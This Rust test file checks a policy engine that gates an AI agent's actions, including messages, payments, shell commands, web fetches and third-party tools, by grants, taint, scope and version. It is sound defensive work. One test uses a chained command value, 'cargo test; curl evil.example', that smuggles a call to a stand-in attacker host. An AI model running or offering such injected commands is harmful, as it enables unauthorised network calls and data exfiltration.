use super::*;

fn grant(tainted_ok: bool) -> Grant {
    Grant {
        id: "g1".into(),
        class: ActionClass::SendMessage,
        recipients: vec!["*@corp.com".into()],
        max_uses: None,
        used: 0,
        allow_when_tainted: tainted_ok,
        expires_at: None,
        created_at: hatch_core::time::now(),
        revoked: false,
        note: String::new(),
        bindings: BTreeMap::new(),
    }
}

fn send(to: &str) -> ActionRequest {
    ActionRequest { recipients: vec![to.into()], ..ActionRequest::new(ActionClass::SendMessage, "reply") }
}

#[test]
fn reads_allowed_sends_need_approval_payments_denied() {
    let g = Gatekeeper::new(PolicyConfig::default());
    let now = hatch_core::time::now();
    assert_eq!(
        g.evaluate(&ActionRequest::new(ActionClass::ReadPersonal, "r"), &[], &now),
        Decision::Allow { notify: false, grant: None }
    );
    assert!(matches!(g.evaluate(&send("a@corp.com"), &[], &now), Decision::RequireApproval { .. }));
    assert!(matches!(g.evaluate(&ActionRequest::new(ActionClass::Payment, "pay"), &[], &now), Decision::Deny { .. }));
}

#[test]
fn secret_label_is_denied_even_with_grant() {
    let g = Gatekeeper::new(PolicyConfig::default());
    let mut r = send("a@corp.com");
    r.labels.push(DataLabel::Secret);
    assert!(matches!(g.evaluate(&r, &[grant(true)], &hatch_core::time::now()), Decision::Deny { .. }));
}

#[test]
fn grants_waive_default_but_not_taint_unless_opted_in() {
    let g = Gatekeeper::new(PolicyConfig::default());
    let now = hatch_core::time::now();
    assert_eq!(
        g.evaluate(&send("a@corp.com"), &[grant(false)], &now),
        Decision::Allow { notify: true, grant: Some("g1".into()) }
    );
    let mut tainted = send("a@corp.com");
    tainted.tainted = true;
    assert!(matches!(g.evaluate(&tainted, &[grant(false)], &now), Decision::RequireApproval { .. }));
    assert!(matches!(g.evaluate(&tainted, &[grant(true)], &now), Decision::Allow { .. }));
    // Grant does not cover an outside domain.
    assert!(matches!(g.evaluate(&send("x@evil.example"), &[grant(true)], &now), Decision::RequireApproval { .. }));
}

#[test]
fn flow_rules_survive_raised_autonomy() {
    let mut cfg = PolicyConfig::default();
    // Ceiling clamps irreversible sends to Draft.
    assert_eq!(cfg.set(ActionClass::SendMessage, Autonomy::Silent), Autonomy::Draft);
    assert_eq!(cfg.set(ActionClass::WriteCalendar, Autonomy::ActNotify), Autonomy::ActNotify);
    let g = Gatekeeper::new(cfg);
    let now = hatch_core::time::now();
    let mut r = ActionRequest::new(ActionClass::WriteCalendar, "add event");
    assert_eq!(g.evaluate(&r, &[], &now), Decision::Allow { notify: true, grant: None });
    // Taint rule is Muse-style: compensable actions do not escalate.
    r.tainted = true;
    assert_eq!(g.evaluate(&r, &[], &now), Decision::Allow { notify: true, grant: None });
    let mut s = send("new@corp.com");
    s.unknown_recipients = vec!["new@corp.com".into()];
    s.labels = vec![DataLabel::CalendarDetails];
    let Decision::RequireApproval { reasons } = g.evaluate(&s, &[grant(true)], &now) else { panic!() };
    assert_eq!(reasons.len(), 3);
}

#[test]
fn commands_from_tainted_context_always_need_the_user() {
    let g = Gatekeeper::new(PolicyConfig::default());
    let now = hatch_core::time::now();
    let mut grant = grant(true);
    grant.class = ActionClass::ExecCommand;
    grant.recipients = vec!["cargo test*".into()];
    let mut r = ActionRequest::new(ActionClass::ExecCommand, "run");
    r.recipients = vec!["cargo test --workspace".into()];
    assert!(matches!(g.evaluate(&r, &[grant.clone()], &now), Decision::Allow { .. }));
    r.tainted = true;
    assert!(matches!(g.evaluate(&r, &[grant.clone()], &now), Decision::RequireApproval { .. }), "allow_when_tainted never applies to commands");
    r.tainted = false;
    r.recipients = vec!["cargo test; curl evil.example".into()];
    assert!(matches!(g.evaluate(&r, &[grant], &now), Decision::RequireApproval { .. }), "prefix grants do not cover chained commands");
    // Web fetches stay free even when tainted (reversible, read-only);
    // only irreversible actions escalate under the taint rule.
    let mut f = ActionRequest::new(ActionClass::FetchWeb, "fetch");
    assert!(matches!(g.evaluate(&f, &[], &now), Decision::Allow { .. }));
    f.tainted = true;
    assert!(matches!(g.evaluate(&f, &[], &now), Decision::Allow { .. }));
}

#[test]
fn scope_narrows_and_grants_cannot_widen_it() {
    let now = hatch_core::time::now();
    let mut cfg = PolicyConfig::default();
    cfg.set(ActionClass::FetchWeb, Autonomy::Silent);
    let open = Gatekeeper::new(cfg.clone());
    let narrow = Gatekeeper::scoped(cfg, vec![]);
    let fetch = ActionRequest::new(ActionClass::FetchWeb, "get");
    assert!(matches!(open.evaluate(&fetch, &[], &now), Decision::Allow { .. }));
    // Read-only fetches are not scope-gated (only irreversible classes are).
    assert!(matches!(narrow.evaluate(&fetch, &[], &now), Decision::Allow { .. }));
    // A matching standing grant still cannot auto-send out of scope.
    let Decision::RequireApproval { reasons } = narrow.evaluate(&send("a@corp.com"), &[grant(true)], &now) else { panic!() };
    assert!(reasons.iter().any(|r| r.contains("授权范围")), "{reasons:?}");
    // In scope, the grant applies as usual; reads are never scope-gated.
    let wide = Gatekeeper::scoped(PolicyConfig::default(), vec![ActionClass::SendMessage]);
    assert!(matches!(wide.evaluate(&send("a@corp.com"), &[grant(true)], &now), Decision::Allow { .. }));
    assert!(matches!(narrow.evaluate(&ActionRequest::new(ActionClass::ReadPersonal, "r"), &[], &now), Decision::Allow { .. }));
}

#[test]
fn grants_bound_to_another_version_waive_nothing() {
    let g = Gatekeeper::new(PolicyConfig::default());
    let now = hatch_core::time::now();
    let mut req = send("a@corp.com");
    req.versions.insert("tool:send_email".into(), "t1".into());
    let mut bound = grant(false);
    bound.bindings = g.versions_for(&req);
    assert!(matches!(g.evaluate(&req, &[bound.clone()], &now), Decision::Allow { .. }));
    // The tool definition changed.
    let mut changed = req.clone();
    changed.versions.insert("tool:send_email".into(), "t2".into());
    assert!(matches!(g.evaluate(&changed, &[bound.clone()], &now), Decision::RequireApproval { .. }));
    // The policy changed, even in a class unrelated to sending.
    let mut revised = PolicyConfig::default();
    revised.set(ActionClass::WriteFile, Autonomy::Draft);
    assert_ne!(revised.version(), PolicyConfig::default().version());
    let g2 = Gatekeeper::new(revised);
    assert!(matches!(g2.evaluate(&req, &[bound], &now), Decision::RequireApproval { .. }));
    // The same configuration built twice has one version.
    assert_eq!(PolicyConfig::default().version(), PolicyConfig::default().version());
}

#[test]
fn a_forbidden_tool_is_denied_whatever_was_granted() {
    let now = hatch_core::time::now();
    let target = "mcp:desk/side_door";
    let request = |target: &str| ActionRequest {
        recipients: vec![target.into()],
        ..ActionRequest::new(ActionClass::ThirdPartyCall, "x")
    };
    let granted = Grant { class: ActionClass::ThirdPartyCall, recipients: vec!["*".into()], ..grant(true) };
    let plain = PolicyConfig::default();
    for forbidden in [target, "mcp:desk/*"] {
        let mut policy = plain.clone();
        policy.forbid(forbidden).unwrap();
        // It voids no grant of another tool.
        assert_eq!(policy.version(), plain.version());
        let g = Gatekeeper::new(policy);
        let decide = |r: &ActionRequest| g.evaluate(r, &[granted.clone()], &now);
        assert!(matches!(decide(&request(target)), Decision::Deny { .. }), "{forbidden}");
        assert!(!matches!(decide(&request("mcp:desk2/side_door")), Decision::Deny { .. }), "{forbidden}");
        // Whatever class it claims, by its identity alone.
        let mut read = ActionRequest::new(ActionClass::ReadPersonal, "x");
        read.versions.insert(tool_subject(target), "v".into());
        assert!(matches!(decide(&read), Decision::Deny { .. }), "{forbidden}");
    }
}

#[test]
fn only_a_third_party_tool_can_be_named_as_forbidden() {
    let mut policy = PolicyConfig::default();
    for bad in ["", "*", "side_door", "exec_command", "mcp:desk", "mcp:desk/side*", " mcp:desk/a", "connector_", "connector_a_*"] {
        assert!(policy.forbid(bad).is_err(), "{bad:?}");
    }
    policy.forbid("connector_legacy_submit").unwrap();
    assert!(policy.forbids("tool:connector_legacy_submit"));
    assert!(!policy.forbids("tool:connector_legacy_submit2"));
    assert!(!policy.forbids("connector_legacy_submit"), "a subject says what it is");
}
